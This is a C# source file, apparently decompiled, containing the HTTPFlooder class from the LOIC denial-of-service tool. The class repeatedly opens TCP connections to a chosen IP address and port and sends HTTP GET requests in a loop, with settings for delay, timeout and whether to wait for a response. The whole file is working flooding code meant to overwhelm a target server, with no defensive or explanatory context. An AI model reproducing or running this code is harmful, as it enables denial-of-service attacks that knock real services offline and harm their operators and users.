using System;
using System.ComponentModel;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Windows.Forms;

namespace LOIC;

internal class HTTPFlooder : IFlooder
{
	private BackgroundWorker bw;

	private long lastAction;

	private Random random = new Random();

	private Timer tTimepoll = new Timer();

	public int Delay { get; set; }

	public int Downloaded { get; set; }

	public int Requested { get; set; }

	public int Failed { get; set; }

	public bool IsFlooding { get; set; }

	public string IP { get; set; }

	public int Port { get; set; }

	public bool Resp { get; set; }

	public ReqState State { get; set; }

	public string Subsite { get; set; }

	public int Timeout { get; set; }

	public HTTPFlooder(string ip, int port, string subSite, bool resp, int delay, int timeout)
	{
		//IL_000c: Unknown result type (might be due to invalid IL or missing references)
		//IL_0016: Expected Obj, but got Unknown
		IP = ip;
		Port = port;
		Subsite = subSite;
		Resp = resp;
		Delay = delay;
		Timeout = timeout;
	}

	public void Start()
	{
		//IL_0013: Unknown result type (might be due to invalid IL or missing references)
		//IL_001d: Expected Obj, but got Unknown
		IsFlooding = true;
		lastAction = Tick();
		tTimepoll = new Timer();
		tTimepoll.Tick += tTimepoll_Tick;
		tTimepoll.Start();
		bw = new BackgroundWorker();
		bw.DoWork += bw_DoWork;
		bw.RunWorkerAsync();
		bw.WorkerSupportsCancellation = true;
	}

	public void Stop()
	{
		IsFlooding = false;
		bw.CancelAsync();
	}

	private static long Tick()
	{
		return DateTime.Now.Ticks / 10000;
	}

	private void bw_DoWork(object sender, DoWorkEventArgs e)
	{
		try
		{
			byte[] bytes = Encoding.ASCII.GetBytes(string.Format("GET {0} HTTP/1.0{1}{1}{1}", Subsite, Environment.NewLine));
			IPEndPoint remoteEP = new IPEndPoint(IPAddress.Parse(IP), Port);
			while (IsFlooding)
			{
				State = ReqState.Ready;
				lastAction = Tick();
				byte[] buffer = new byte[64];
				Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
				State = ReqState.Connecting;
				socket.Connect(remoteEP);
				socket.Blocking = Resp;
				State = ReqState.Requesting;
				socket.Send(bytes, SocketFlags.None);
				State = ReqState.Downloading;
				Requested++;
				if (Resp)
				{
					socket.Receive(buffer, 64, SocketFlags.None);
				}
				State = ReqState.Completed;
				Downloaded++;
				tTimepoll.Stop();
				if (Delay > 0)
				{
					Thread.Sleep(Delay);
				}
			}
		}
		catch
		{
		}
		finally
		{
			IsFlooding = false;
		}
	}

	private void tTimepoll_Tick(object sender, EventArgs e)
	{
		if (Tick() > lastAction + Timeout)
		{
			IsFlooding = false;
			Failed++;
			State = ReqState.Failed;
		}
	}
}
